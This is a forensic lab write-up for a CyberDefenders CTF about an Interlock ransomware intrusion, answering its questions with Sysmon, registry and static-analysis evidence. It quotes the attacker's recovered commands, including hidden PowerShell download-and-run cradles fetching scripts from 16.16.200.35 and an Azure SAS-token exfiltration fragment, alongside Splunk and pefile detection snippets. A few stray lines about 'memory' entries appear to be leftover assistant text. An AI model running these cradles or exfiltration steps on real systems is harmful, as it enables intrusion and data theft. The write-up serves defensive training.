# BYOVD - Hive0163 Lab

<p align="center">
  <img src="image.png" alt="image.png">
</p>

# Table of Contents
- [Context](#context)
- [Scenario](#scenario)
- [Initial Access](#initial-access)
  * [ClickFix Attack](#clickfix-attack)
- [Command and Control](#command-and-control)
- [Persistence](#persistence)
- [Credential Access](#credential-access)
- [Defense Evasion](#defense-evasion)
- [Exfiltration](#exfiltration)
- [Execution](#execution)
  * [TLS Callback Abuse](#tls-callback-abuse)
- [Persistence](#persistence-1)
- [Impact](#impact)
- [Command and Control](#command-and-control-1)
- [Attack Chain](#attack-chain)
  * [Text Tree](#text-tree)
- [Artifacts](#artifacts)
- [Lab Insights](#lab-insights)

# Context

Lab link: [https://cyberdefenders.org/blueteam-ctf-challenges/byovd-hive0163/](https://cyberdefenders.org/blueteam-ctf-challenges/byovd-hive0163/)

Suggested tools: OpenSSL, Event Viewer, CyberChef, VirusTotal, Registry Explorer, IDA Pro ,Python, Detect It Easy, PE-bear, pe-sieve

Tactics: Execution, Persistence, Privilege Escalation, Defense Evasion, Discovery, Collection, Command and Control, Exfiltration, Impact

# Scenario

A mid-sized organization was hit by a sophisticated attack attributed to **Hive0163**, a ransomware group also known as **Interlock Group**. The security team performed a triage collection from the compromised workstation before remediation. Initial triage indicates that an employee was socially engineered into executing a malicious script, which gave the attacker remote access. From there, the attacker escalated privileges, disabled endpoint protection, harvested credentials, exfiltrated sensitive data, and deployed a ransomware encryptor across the system.

You are provided with the triage collection and a suspicious binary recovered from the Recycle Bin. Your task is to reconstruct the full attack chain using disk forensics and then perform deep static analysis of the ransomware payload.

# Initial Access

**Q1**- By examining the disk image, what is the full name of the file that was downloaded and executed via `wscript` as part of the initial access?

Answer: `update.js`

Reason: `jmartin` on `DESKTOP-WS01` fell for a ClickFix-style social-engineering lure. Chrome browsing history, reviewed with DB Browser for SQLite against Chrome's History file, shows a visit to `hxxp://16.16.200.35/` titled "FortiClient VPN - Verification Required" at `2026-05-04 07:56:18.721 UTC`. Consistent with the ClickFix pattern, the fake Virtual Private Network (VPN) verification page silently copied a malicious command to the clipboard and instructed the victim to paste and run it through the Windows Run dialog rather than triggering a browser-native download, explaining the absence of any download artifact in Chrome or Edge history. Approximately 25 seconds later, at `2026-05-04 07:56:43.261 UTC`, Sysmon Event ID 1 (Process Creation) logged a hidden PowerShell one-liner spawned from `explorer.exe` under the `jmartin` session, retrieving a script from `hxxp://16.16.200.35/MintLoader.js`, writing it to `%TEMP%` as `update.js`, and launching it via `wscript.exe`. This confirms `update.js` as the file downloaded and executed on disk, mapping to MITRE ATT&CK T1204 (User Execution).

| Timestamp | Event | Detail |
| --- | --- | --- |
| `2026-05-04 07:56:18.721 UTC` | Chrome visit | `hxxp://16.16.200.35/` titled "FortiClient VPN - Verification Required" (ClickFix lure, T1204/T1566-adjacent) |
| `2026-05-04 07:56:43.261 UTC` | Sysmon EID 1 | `PowerShell.exe` (parent: `explorer.exe`, user: `jmartin`) |

```powershell
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w hidden -ep bypass -c "iwr 'http://16.16.200.35/MintLoader.js' -o $env:TEMP\update.js; wscript $env:TEMP\update.js"
```

```visual-basic
Processguid: {c73af8d8-513b-69f8-6b12-000000005600}
Parentprocessguid: {c73af8d8-0485-69f7-aa0d-000000005600}
```

![image.png](image%201.png)

![image.png](image%202.png)

## ClickFix Attack

ClickFix is a social engineering technique that manipulates a victim into personally executing a malicious command, rather than relying on a drive-by download, malicious attachment, or an exploit to gain code execution. The attacker presents a fake but convincing pretext, commonly a browser update prompt, a CAPTCHA verification page, or, as observed in this intrusion, a fake VPN client verification screen, and instructs the user to open the Windows Run dialog, paste a command, and press Enter. The technique's name derives from its framing: the lure tells the victim that clicking a button or link will "fix" a problem (a broken video player, a failed verification, a required update), when in reality it silently copies a malicious command to the clipboard.

**Mechanism**

The lure page uses JavaScript to write attacker-controlled text to the victim's clipboard, typically via the Clipboard API or a legacy `document.execCommand('copy')` call, without any visible copy action taking place. The victim is shown on-screen instructions ("Press Win+R, then Ctrl+V, then Enter") framed as a fix or verification step. Because the victim manually pastes and executes the command themselves, the payload delivery bypasses browser download protections entirely: no file is written to disk by the browser, no download-and-run chain exists for antivirus or browser-native SmartScreen-type protections to inspect. The pasted command is usually a PowerShell or `mshta` one-liner that retrieves a second-stage script from attacker infrastructure and executes it, as seen here with the retrieval of `MintLoader.js` and its execution via `wscript.exe`.

**Why It Evades Detection**

ClickFix defeats several layers of conventional defense simultaneously. Because the victim types the paste-and-execute action themselves, there is no browser download event, no email attachment, and no exploit chain for endpoint detection and response (EDR) products or mail gateways to flag. The command execution appears to originate from a legitimate user action (the Run dialog, spawned from `explorer.exe`), which is a normal and frequent parent-child relationship on any Windows host, making it far less anomalous on its face than, for example, `winword.exe` spawning `powershell.exe`. Clipboard-based delivery also leaves no artifact in browser history beyond the visited lure page itself, meaning investigators looking only for downloaded files will find nothing, as was the case in this incident where Chrome and Edge history showed only the fake FortiClient VPN verification page and not the actual payload retrieval.

**Detection Method**

Detection focuses on the process lineage and command-line content rather than the delivery mechanism, since the delivery itself is largely invisible to file and network-based controls. A Splunk query targeting Sysmon Event ID 1 (Process Creation) for PowerShell processes spawned directly from `explorer.exe` with hidden-window or execution-policy-bypass flags is a strong starting signal.

```
index=sysmon EventCode=1 ParentImage="*\\explorer.exe" Image="*\\powershell.exe"
| search CommandLine="*-w hidden*" OR CommandLine="*-windowstyle hidden*" OR CommandLine="*-ep bypass*" OR CommandLine="*-enc*"
| table _time, User, ParentImage, Image, CommandLine, ProcessGuid
```

Correlating this with browser history artifacts (visited Uniform Resource Locators (URLs) shortly before the PowerShell spawn, absent any corresponding download event) strengthens the ClickFix hypothesis, since the timing gap between the lure page visit and the process creation event is typically short, in this case approximately 25 seconds.

**Critical Keywords**

Clipboard API, `document.execCommand`, Run dialog (`Win+R`), hidden window flag (`-w hidden`), execution policy bypass (`-ep bypass`), fake verification/CAPTCHA lure, paste-and-execute.

**Significance**

ClickFix represents a broader shift in initial access tradecraft away from exploiting software vulnerabilities toward exploiting user behavior and trust in familiar interface patterns. Because it requires no macro, no exploit, and no executable attachment, it sidesteps a large share of email and endpoint file-based detection investments. For defenders, this pushes the detection burden further down the kill chain, toward process lineage, command-line inspection, and user-behavior monitoring, and reinforces the value of user-awareness training specifically addressing the Run-dialog paste pattern, since technical controls alone have limited visibility into the delivery stage.

**MITRE ATT&CK Mapping**

- T1204 (User Execution): the victim manually executes the malicious command.
- T1204.001/T1566-adjacent (Malicious Link): the fake verification page acts as the initial lure.
- T1059.001 (Command and Scripting Interpreter: PowerShell): the pasted command invokes PowerShell to retrieve and execute the next stage.Saved as pattern #17 in memory.

# Command and Control

**Q2**- What is the IP address of the attacker's command and control server?

Answer: `16.16.200.35`

Reason: The command-and-control (C2) infrastructure used by the attacker resolves to `16.16.200.35`, the same host that served `MintLoader.js` (saved locally as `update.js`) during initial access. This overlap indicates the IP address functioned as both the payload delivery endpoint and the ongoing C2 endpoint for the intrusion, consistent with a single-host infrastructure model rather than separate staging and control servers.

**Q3**- What port number did the attacker use for the persistent reverse shell connection?

Answer: `4443`

Reason: Following execution of `update.js`, the attacker pivoted from a Node.js-based loader (`node.exe` running `k4myle3i.dll`) into a chain of nested `cmd.exe`/`powershell.exe` invocations. This chain downloaded and executed a second-stage script named `revshell` from the same command-and-control (C2) host, establishing an outbound TCP connection from `DESKTOP-WS01` (`10.10.11.145:65271`) to `16.16.200.35:4443`. Port `4443` is confirmed as the persistent reverse shell channel at `2026-05-04 08:04`, consistent with MITRE ATT&CK techniques T1059.001/T1059.003 (PowerShell/Windows Command Shell).

```powershell
# Process lineage
└── [T1204] wscript.exe (update.js)
│    ProcessGuid: {c73af8d8-513f-69f8-7012-000000005600}

── [T1059.003] cmd.exe (PID 7252)
│    ProcessGuid: {c73af8d8-5202-69f8-8712-000000005600}
│    ParentProcessGuid: {c73af8d8-514a-69f8-7312-000000005600} (node.exe, PID 12976)
│
└── [T1059.001] powershell.exe (PID 8680)
│    ProcessGuid: {c73af8d8-52f1-69f8-a512-000000005600}
│    ParentProcessGuid: {c73af8d8-52f1-69f8-a412-000000005600} (cmd.exe, PID 12608)
│
└── [EID 3] Network Connection (same ProcessGuid: {c73af8d8-52f1-69f8-a512-000000005600})
     10.10.11.145:65271 → 16.16.200.35:4443
```

# Persistence

**Q4**- What is the name of the registry Run key value used by the attacker to maintain persistence on the system?

Answer: `NodeRuntimeCheck`

Reason: Registry-based persistence was established through the Run key value `NodeRuntimeCheck`, created at `2026-05-04 07:56:58.029 UTC` under `HKU\S-1-5-21-403280985-4081385913-4248903659-1002\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\NodeRuntimeCheck` (T1547.001), pointing to `"C:\Users\jmartin\AppData\Roaming\node-v22.11.0-winx64\node.exe" "C:\Users\jmartin\AppData\Roaming\node-v22.11.0-winx64\k4myle3i.dll"`. The benign-sounding key name masks a Node.js-based implant. The same obfuscated PowerShell process, ProcessGuid `{c73af8d8-5145-69f8-7212-000000005600}`, set this key five seconds after retrieving stage-2 from `hxxp://16.16.200.35/1.php?s=449e2bae-3b8a-4eb8-a9b6-ac087f1bb665`, directly chaining from the `update.js`/ClickFix initial-access sequence.

Prefetch for `NODE.EXE` (`NODE.EXE-48AF1A74.pf`) confirms a single execution, run count `1`, last run `2026-05-04 07:56:59`, matching the reconnaissance activity observed under that process. This indicates the persistence mechanism was registered but never re-triggered by a subsequent logon or reboot within the collected window. `k4myle3i.dll` is assessed with high confidence, based on execution and command-line behavior rather than recovered file content, as script content disguised with a `.dll` extension, consistent with the extension-mismatch technique already observed with `update.js`.

| Timestamp | Event | Detail |
| --- | --- | --- |
| `2026-05-04 07:56:53.845 UTC` | Stage-2 retrieval | `iex` of `hxxp://16.16.200.35/1.php?s=449e2bae-3b8a-4eb8-a9b6-ac087f1bb665` |
| `2026-05-04 07:56:58.029 UTC` | Registry persistence | `NodeRuntimeCheck` Run key created |
| `2026-05-04 07:56:59` | Prefetch | `NODE.EXE-48AF1A74.pf`, run count 1 |

![image.png](image%203.png)

**Q5**- What is the filename of the InterlockRAT payload that is executed by the legitimate Node.js binary?

Answer: `k4myle3i.dll`

Reason: Malware analysis attributes this activity to the InterlockRAT malware family, with `k4myle3i.dll` confirmed as the actual Remote Access Trojan (RAT) payload executed by the legitimate `node.exe` binary via `"C:\Users\jmartin\AppData\Roaming\node-v22.11.0-winx64\node.exe" "C:\Users\jmartin\AppData\Roaming\node-v22.11.0-winx64\k4myle3i.dll"` (ProcessGuid `{c73af8d8-514a-69f8-7312-000000005600}`, PID `12976`). Prefetch confirms first launch at `2026-05-04 07:56:59 UTC`, and this process is consistently observed as the parent across every subsequent Sysmon event in the intrusion, spawning the `cmd.exe`/`powershell.exe` chains used for reconnaissance (`whoami`, `systeminfo`), the unresolved `shellshell` command, and repeated `revshell` retrievals from `hxxp://16.16.200.35/scripts/revshell` between `07:56:59 UTC` and `08:04:01 UTC`. This confirms `k4myle3i.dll` as the InterlockRAT implant driving all post-exploitation activity on `DESKTOP-WS01`.

New Process GUID anchor from the RAY payload: `{c73af8d8-514a-69f8-7312-000000005600}`

![image.png](image%204.png)

# Credential Access

Q6- What is the full path of the directory used by the attacker to stage credential harvesting tools?

Answer: `C:\ProgramData\Microsoft\DeviceSync`

Reason: The attacker staged credential-harvesting tooling in `C:\ProgramData\Microsoft\DeviceSync`, a directory disguised under a legitimate-sounding Microsoft path to blend in with normal system telemetry. At `2026-05-04 08:05:13.317 UTC`, the InterlockRAT process (`k4myle3i.dll` under `node.exe`, ProcessGuid `{c73af8d8-514a-69f8-7312-000000005600}`) spawned its familiar `cmd.exe /d /s /c` wrapper to fetch and execute a script from `hxxp://16.16.200.35/scripts/creds`, chaining through nested `cmd.exe` (PID `11660` -> `11416`) into `powershell.exe` (PID `12784`, `08:05:13.375 UTC`). That PowerShell process invoked two `rundll32.exe` instances via MITRE ATT&CK T1218.011 (Signed Binary Proxy Execution: Rundll32): first `move.dll,start -k "C:\ProgramData\Microsoft\DeviceSync\key.der"` at `08:05:14.196 UTC`, followed by `klg.dll,_0` at `08:05:17.259 UTC`.

Process lineage:

```powershell
└── [RAT] node.exe (k4myle3i.dll)
│    ProcessGuid: {c73af8d8-514a-69f8-7312-000000005600}
│
└── [T1059.003] cmd.exe (wrapper)
│    ProcessGuid: {c73af8d8-5339-69f8-a712-000000005600}
│    ParentProcessGuid: {c73af8d8-514a-69f8-7312-000000005600}
│
└── [T1059.003] cmd.exe (IEX powershell)
│    ProcessGuid: {c73af8d8-5339-69f8-a912-000000005600}
│    ParentProcessGuid: {c73af8d8-5339-69f8-a712-000000005600}
│
└── [T1059.001] powershell.exe (IEX creds script)
│    ProcessGuid: {c73af8d8-5339-69f8-aa12-000000005600}
│    ParentProcessGuid: {c73af8d8-5339-69f8-a912-000000005600}
│
└── [T1218.011] rundll32.exe
     ProcessGuid: {c73af8d8-533d-69f8-ad12-000000005600}
     ParentProcessGuid: {c73af8d8-5339-69f8-aa12-000000005600}
     "C:\Windows\system32\rundll32.exe" "C:\ProgramData\Microsoft\DeviceSync\klg.dll",_0
     "C:\Windows\system32\rundll32.exe" "C:\ProgramData\Microsoft\DeviceSync\move.dll",start -k "C:\ProgramData\Microsoft\DeviceSync\key.der" 
```

![image.png](image%205.png)

**Summary So Far**

- Q1 (Initial Access) — `update.js`. Real root cause: a ClickFix lure — Chrome visited a fake "FortiClient VPN - Verification Required" page hosted on `16.16.200.35` (`07:56:18 UTC`), which got jmartin to paste/run a hidden PowerShell one-liner (`07:56:43 UTC`) that pulled `MintLoader.js` and ran it as `update.js` via `wscript`. That's why no browser download artifact existed.
- Q2 (C2) — `16.16.200.35` — hosts the lure, `MintLoader.js`, second-stage script, and reverse shell.
- Q3 (C2 port) — `4443`, reverse shell established via a chain from `update.js` → obfuscated PowerShell (curl-alias trick) → Node.js RAT.
- Q4 (Persistence) — Run key `NodeRuntimeCheck` (`07:56:58 UTC`, T1547.001), pointing `node.exe` at `k4myle3i.dll`. Prefetch confirmed `node.exe` ran exactly once.
- Q5 (RAT payload) — `k4myle3i.dll`, the InterlockRAT payload, run as `node.exe`'s script argument (assessed with high confidence as JS content disguised with a `.dll` extension — file itself unrecoverable from disk/MFT).
- Q6 (Credential access staging) — `C:\ProgramData\Microsoft\DeviceSync`, hosting `move.dll` and `klg.dll` , loaded via `rundll32.exe` (T1218.011) at `08:05:14`/`08:05:17 UTC` after the RAT fetched a `/scripts/creds` script.

# Defense Evasion

**Q7**- What is the name of the vulnerable driver used by the attacker to disable endpoint protection?

Answer: `winhvr.sys`

Reason: The attacker exploited a BYOVD (Bring Your Own Vulnerable Driver) technique using `winhvr.sys`, staged in the same `C:\ProgramData\Microsoft\DeviceSync` directory used for the earlier credential-harvesting tools. At `2026-05-04 08:05:35.956 UTC`, the InterlockRAT process (`k4myle3i.dll`) issued its standard `cmd.exe /d /s /c` wrapper to fetch and execute a script from `hxxp://16.16.200.35/scripts/byovd`. That PowerShell process (PID `11132`) then ran `sc.exe` (T1543.003, Windows Service) at `08:05:36.679 UTC` to register the driver as a kernel-mode service: `sc.exe create WinDevSync binPath= C:\ProgramData\Microsoft\DeviceSync\winhvr.sys type= kernel start= demand`. The malicious service name `WinDevSync` was chosen to blend in with the earlier `DeviceSync` naming theme. Loading a vulnerable signed kernel driver this way follows the classic BYOVD abuse path, granting kernel-level primitives to a user-mode attacker, most commonly leveraged here to kill or blind endpoint detection and response (EDR) or antivirus (AV) processes.

```powershell
2026-05-04 08:05:35.956 UTC node.exe RAT DLL  {c73af8d8-514a-69f8-7312-000000005600}
└──> 2026-05-04 08:05:35.956 - iex(byovd script) via cmd/powershell chain {c73af8d8-5350-69f8-b612-000000005600}
└──> 2026-05-04 08:05:36.679 UTC  sc.exe create WinDevSync {c73af8d8-5350-69f8-b712-000000005600}
    binPath= C:\ProgramData\Microsoft\DeviceSync\winhvr.sys
    type= kernel
    start= demand
```

![image.png](image%206.png)

**Q8**- What is the CVE identifier of the vulnerability exploited by the attacker to load a kernel driver and terminate endpoint protection?

Answer: CVE-2025-61155

Reason: The renamed driver `C:\ProgramData\Microsoft\DeviceSync\winhvr.sys` was confirmed via Sysmon Driver Load (`2026-05-04 08:11:54.379 UTC`) with SHA1 `7556AE58C215B8245A43F764F0676C7A8F0FDD1A`, signed by Fedeen Games Limited with a valid signature status. Cross-referencing that hash against public reporting, specifically Fortinet's Interlock ransomware writeup, identifies this as a signed anti-cheat driver originally named `GameDriverX64.sys`, disguised in Fortinet's documented sample as `UpdateCheckerX64.sys` and in this lab as `winhvr.sys`. The driver (v7.23.4.7 and earlier) is vulnerable to CVE-2025-61155, an access-control flaw in one of its `IOCTL` handlers: a user-mode process can open a handle to the driver device and issue crafted `IOCTL` requests that execute in kernel-mode context without authentication or access validation, allowing termination of arbitrary processes, including security and EDR services, without requiring administrative privileges. This is a textbook BYOVD abuse case: the attacker loads a legitimately signed, vulnerable third-party driver via `sc.exe` (T1543.003, as seen in Q7) purely to gain a kernel-level primitive it was never designed to expose to an unprivileged caller.

```
Driver Path (this incident): C:\ProgramData\Microsoft\DeviceSync\winhvr.sys
Original Driver Name: GameDriverX64.sys
Alternate Alias (Fortinet reporting): UpdateCheckerX64.sys, from: https://www.fortinet.com/uk/blog/threat-research/interlock-ransomware-new-techniques-same-old-tricks
SHA1: 7556AE58C215B8245A43F764F0676C7A8F0FDD1A
Signer: Fedeen Games Limited
CVE: CVE-2025-61155, from: https://github.com/pollotherunner/CVE-2025-61155/blob/main/advisory.md
Affected Versions: v7.23.4.7 and earlier
Vulnerability Class: Access-control flaw in IOCTL handler (unauthenticated arbitrary process termination)
MITRE ATT&CK: T1543.003, T1068
```

![image.png](image%207.png)

**Q9**- Across all PowerShell scripts used in the attack, what is the name of the shared obfuscation function used to convert integer arrays into strings?

Answer: `cS`

Reason: Across the attacker's PowerShell scripts (`creds`, `byovd`, `exfil`), the shared string-deobfuscation helper is `cS`, defined as `function cS([int[]]$a){-join($a|%{[char]$_})}`. It takes an array of integers and joins their corresponding ASCII characters into a string, functionally the same technique as the earlier manually-decoded char-code array (`$ubmhgdtak=(7445,...);[char]($oqvnskuclhi-7341)`) from the initial-access stage, just consolidated into a reusable function. This was recovered by correlating the Sysmon EID 1 process-creation event for `powershell.exe` (PID `8656`, `2026-05-04 08:16:29.970 UTC`, spawned via `iex((New-Object Net.WebClient).DownloadString('http://16.16.200.35/scripts/exfil'))`) with the PowerShell Operational log's Script Block Logging entry (EID 4104, `2026-05-04 08:16:30.531 UTC`) for the same process, which captures the actual script content executed rather than just the retrieval command line. Decoding the array passed to `cS` in this script, `@(77,105,99,114,111,115,111,102,116,92,68,101,118,105,99,101,83,121,110,99)`, yields `Microsoft\DeviceSync`, confirming the exfiltration stage reuses the same staging directory as the credential-harvesting (Q6) and BYOVD (Q7/Q8) stages.

Note: You can add custom columns in Event Log Viewer using custom columns by right-clicking on the column names then configuring the additional `ProcessID` field as shown below by extracting it from the table.

```powershell
function cS([int[]]$a){-join($a|%{[char]$_})}
$sD = Join-Path $env:ProgramData (cS @(77,105,99,114,111,115,111,102,116,92,68,101,118,105,99,101,83,121,110,99))
# decodes to: Microsoft\DeviceSync
```

![image.png](image%208.png)

![image.png](image%209.png)

![image.png](image%2010.png)

![image.png](image%2011.png)

# Exfiltration

Q10- What is the name of the Azure storage account the attacker used to exfiltrate stolen data?

Answer: `intaborsstorage`

Reason: The attacker exfiltrated stolen data to an Azure Blob Storage container named `intaborsstorage`, decoded from the exfil script's `cS @(105,110,116,97,98,111,114,115,115,116,111,114,97,103,101)` call. The same script, retrieved via the Sysmon EID 1 process-creation event for `powershell.exe` (PID `8656`, `2026-05-04 08:16:29.970 UTC`, pulled via `iex(DownloadString('http://16.16.200.35/scripts/exfil'))`), constructs the destination Uniform Resource Locator (URL) `https://intaborsstorage.blob.core.windows.net/data?$tk`, using a Shared Access Signature (SAS) token (`sv=2023-01-03&st=...&se=...&sr=c&sp=rwdlac&sig=...`) scoped to container-level read, write, delete, list, add, and create permissions (`sp=rwdlac`). This is a valid Azure Blob Storage abuse technique for cloud-based data exfiltration, blending outbound traffic with legitimate Azure infrastructure rather than routing through a bespoke command-and-control (C2) exfil channel.

PowerShell ProcessGuid: `{c73af8d8-55dd-69f8-1113-000000005600}`

```powershell
powershell  -ep bypass -c "iex((New-Object Net.WebClient).DownloadString('http://16.16.200.35/scripts/exfil'))"

$aP = Join-Path $sD $aN
$sa = cS @(105,110,116,97,98,111,114,115,115,116,111,114,97,103,101)
$tk = 'sv=2023-01-03&st=2025-01-01T00%3A00%3A00Z&se=2026-01-01T00%3A00%3A00Z&sr=c&sp=rwdlac&sig=K8f3j2kLm9QzV4bNx%2BwP7hR5tYs1dA%3D'
$dest = "hxxps://$sa.blob.core.windows.net/data?$tk"
```

![image.png](image%2012.png)

![image.png](image%2013.png)

![image.png](image%2014.png)

# Execution

Q11- What is the SHA-256 hash of the ransomware binary recovered from the Recycle Bin?

Answer: `4A97599FF5823166112D9221D0E824AF7896F6CA40CD3948EC129533787A3EA9`

Reason: The ransomware binary recovered from the Recycle Bin, `$RJOJ0OM.exe`, under the `S-1-5-21-403280985-4081385913-4248903659-1002` Security Identifier (SID) folder matching jmartin's SID seen throughout this incident, hashes to SHA256 `4A97599FF5823166112D9221D0E824AF7896F6CA40CD3948EC129533787A3EA9`, computed via `Get-FileHash` directly against the recovered file path in the disk image.

```
Recovered File: $RJOJ0OM.exe
Recycle Bin SID Folder: S-1-5-21-403280985-4081385913-4248903659-1002 (jmartin)
SHA256: 4A97599FF5823166112D9221D0E824AF7896F6CA40CD3948EC129533787A3EA9
Hashing Method: Get-FileHash (disk image path)
```

```powershell
PS C:\Users\Administrator\Desktop\Start Here\Artifacts\Disk Image\DESKTOP-WS01-C.326404acb419e246-F.D7S5KCJQU4B9E\uploads\auto\C%3A\$Recycle.Bin\S-1-5-21-403280985-4081385913-4248903659-1002> Get-FileHash '.\$RJOJ0OM.exe'

Algorithm       Hash                                                                   Path
---------       ----                                                                   ----
SHA256          4A97599FF5823166112D9221D0E824AF7896F6CA40CD3948EC129533787A3EA9       C:\Users\Administrator\Desktop\Start Here\Artifacts\Disk Image\DESKTOP-WS01-C.326404acb419e246-F.D7S5KCJQU4...<SNIP>
```

Q12- Static analysis of the recovered binary reveals high entropy across its sections, indicating it is packed. What PE mechanism does the packer abuse to execute unpacking code before the entry point?

Answer: TLS callbacks

Reason: Static analysis of the ransomware binary (SHA256 `4A97599FF5823166112D9221D0E824AF7896F6CA40CD3948EC129533787A3EA9`) shows high entropy across its sections, indicating packing. The mechanism it abuses to execute unpacking code ahead of the declared entry point is Thread Local Storage (TLS) callbacks. The Portable Executable (PE) Optional Header Data Directory includes an `IMAGE_DIRECTORY_ENTRY_TLS` entry pointing to an `IMAGE_TLS_DIRECTORY` structure, whose `AddressOfCallBacks` field holds a null-terminated array of function pointers that the Windows loader is required to invoke at process and thread lifecycle events. Critically, the process-attach callback fires before the loader transfers control to `AddressOfEntryPoint`. By placing its unpacking stub inside a TLS callback, the packer executes and reconstructs the real payload in memory before execution ever reaches the point most debuggers, sandboxes, and automated unpacking tools anchor their initial breakpoint or monitoring hooks on, giving it a stealth window to both unpack and perform anti-analysis checks unobserved.

Using `pe-bear` to navigate the Optional Header's Data Directories, the TLS Directory entry (RVA `0x1220E0`, size `0x1C`) confirmed the binary registers TLS callbacks, with `AddressOfCallBacks` = `0x4C9A10` pointing to the array of callback function pointers the loader invokes before `AddressOfEntryPoint` — visually validating the packer's use of this mechanism to run unpacking/anti-analysis code early.

```powershell
PE Optional Header -> Data Directory[IMAGE_DIRECTORY_ENTRY_TLS]
    -> IMAGE_TLS_DIRECTORY
        -> AddressOfCallBacks[] (function pointers)
            Loader invokes these on DLL_PROCESS_ATTACH
            BEFORE jumping to AddressOfEntryPoint
```

![image.png](image%2015.png)

![image.png](image%2016.png)

![image.png](image%2017.png)

![image.png](image%2018.png)

## TLS Callback Abuse

TLS Callback Abuse is a technique where a Portable Executable (PE) binary places code inside a Thread Local Storage (TLS) callback function so that it executes before the Windows loader transfers control to the binary's declared entry point (`AddressOfEntryPoint`). Rather than relying on the normal `main()`/`WinMain()` flow to kick off malicious logic, the attacker hijacks a legitimate PE feature meant for per-thread data initialization and uses it as an early-execution hook, both to unpack a payload in memory and to run anti-analysis checks before conventional tooling starts watching.

**Mechanism**

TLS itself is a legitimate operating system and C Runtime (CRT) feature. Some variables need a separate, independent copy per thread rather than being shared globally, for example `errno`-style state or per-thread buffers. Windows supports this by giving each thread its own private storage slot for these variables, allocated and initialized whenever a new thread starts. That storage has to exist before any of the program's own code runs, since the program's first instructions might otherwise reference TLS variables that haven't been set up yet. To guarantee this ordering, the PE format lets a binary register special functions called TLS callbacks, which the OS loader is required to invoke automatically at defined lifecycle events: process start, thread start, thread exit, and process exit. Critically, the process-start callback fires before the loader hands control to `AddressOfEntryPoint`.

This is declared in the PE file's Optional Header, which contains a Data Directory array, a fixed list of relative virtual address (RVA) and size pairs, each pointing to a structure the loader knows how to process (imports, exports, resources, relocations, and so on). One of those slots is the TLS Directory (`IMAGE_DIRECTORY_ENTRY_TLS`). A non-zero RVA and size in that slot tells the loader the binary has registered TLS data. That slot points to a small structure, `IMAGE_TLS_DIRECTORY`, which holds, among other fields, an `AddressOfCallBacks` pointer referencing a null-terminated array of function pointers. The loader walks this array and calls every function in it at each lifecycle event.

The loader's actual sequence when mapping a PE and preparing to start it: resolve imports, apply relocations, invoke any TLS callbacks (process-attach), and only then jump to `AddressOfEntryPoint`. A packer or malware author abuses this ordering by writing their unpacking stub, decryption routine, or anti-analysis checks into a TLS callback instead of the entry point, guaranteeing it runs first and, in many cases, guaranteeing the unpacking work itself physically happens there rather than merely hiding a check.

**Why It Evades Detection**

Debuggers, sandboxes, and many automated unpacking and analysis tools anchor their first breakpoint or their monitoring and hooking at `AddressOfEntryPoint`, since that is the officially declared start of execution. Because TLS callbacks run before that point, code placed there executes in a window where most tooling simply is not watching yet. This buys the packer a safe place to do its real unpacking work: the actual decompression or decryption routine that reconstructs the original malicious payload in memory can run inside a TLS callback, finish unpacking, and only then let the loader proceed to `AddressOfEntryPoint`, which by that point may already reference the now-unpacked, real code. The same window is also used to perform anti-analysis and anti-debugging checks. By the time a debugger or sandbox reaches the entry point, the payload may already be fully decrypted in memory and evasive branches already taken, leaving analysts staring at a clean or already-compromised execution state.

**Detection Method**

Static detection centers on inspecting the PE header directly for the presence and target of TLS callbacks rather than relying on entry-point-based dynamic analysis.

```
# Static check with a tool like pefile (Python) to enumerate TLS callbacks
python3 -c "
import pefile
pe = pefile.PE('sample.exe')
if hasattr(pe, 'DIRECTORY_ENTRY_TLS'):
    for cb in pe.DIRECTORY_ENTRY_TLS.struct.AddressOfCallBacks_list:
        print(hex(cb))
"
```

Dynamically, analysts should configure debuggers to break on TLS callback execution explicitly (most modern disassemblers/debuggers such as x64dbg support a "break on TLS callback" option) rather than the default entry-point breakpoint. High-entropy section data combined with a populated `IMAGE_DIRECTORY_ENTRY_TLS` is a strong static heuristic for packed samples using this technique.

**Critical Keywords**

Thread Local Storage (TLS), `IMAGE_DIRECTORY_ENTRY_TLS`, `IMAGE_TLS_DIRECTORY`, `AddressOfCallBacks`, process-attach callback, pre-entry-point execution, entry-point breakpoint evasion.

**Significance**

TLS Callback Abuse illustrates a recurring theme in evasive malware design: rather than inventing new low-level primitives, adversaries repurpose a legitimate, well-documented PE feature in a way that quietly breaks the assumptions built into standard analysis tooling. Because the technique relies entirely on documented Windows loader behavior rather than any vulnerability, it cannot be patched away, and defenders must instead adjust their tooling and default breakpoint behavior to account for it. Its presence in a sample is also a reasonably strong signal of packing or deliberate anti-analysis intent, since legitimate software rarely places meaningful logic in TLS callbacks.

**MITRE ATT&CK Mapping**

- T1027.002 (Obfuscated Files or Information: Software Packing): the TLS callback is used to house the unpacking stub for the packed payload.
- T1622 (Debugger Evasion): the same callback window is used to perform anti-analysis and anti-debugging checks ahead of standard breakpoints.Memory entry #18 updated with the enriched TLS primer content merged in.

Q13- The recovered ransomware presents fake version information to appear benign. What is the name shown as its product/company in the PE version info?

Answer: `chorussing`

Reason: The ransomware binary presents fake version metadata in its `.rsrc` section to masquerade as legitimate software, listing both `CompanyName` and `ProductName` as `chorussing` (with `FileDescription` as `chorussing Team` and copyright as `Copyright (C) 2024 chorussing Team`), version `1.0.5.0`/`1.0.5`. This was recovered via string extraction over the `.rsrc` section, showing the full version-info resource block with `CompanyName`, `FileDescription`, `FileVersion`, `InternalName`, `LegalCopyright`, `OriginalFilename`, `ProductName`, and `ProductVersion` fields all populated with the fabricated `chorussing` branding, a common evasion technique to make the binary appear as a legitimate application at a glance during triage.

```nasm
12147	0012197a	0052417a	Section(4)['.rsrc']	0b	U	CompanyName
12148	00121994	00524194	Section(4)['.rsrc']	0f	U	chorussing Team
12149	001219ba	005241ba	Section(4)['.rsrc']	0f	U	FileDescription
12150	001219dc	005241dc	Section(4)['.rsrc']	0a	U	chorussing
12151	001219fa	005241fa	Section(4)['.rsrc']	0b	U	FileVersion
12152	00121a14	00524214	Section(4)['.rsrc']	07	U	1.0.5.0
12153	00121a2a	0052422a	Section(4)['.rsrc']	0c	U	InternalName
12154	00121a44	00524244	Section(4)['.rsrc']	0a	U	chorussing
12155	00121a62	00524262	Section(4)['.rsrc']	0e	U	LegalCopyright
12156	00121a80	00524280	Section(4)['.rsrc']	22	U	Copyright (C) 2024 chorussing Team
12157	00121ace	005242ce	Section(4)['.rsrc']	10	U	OriginalFilename
12158	00121af0	005242f0	Section(4)['.rsrc']	0a	U	chorussing
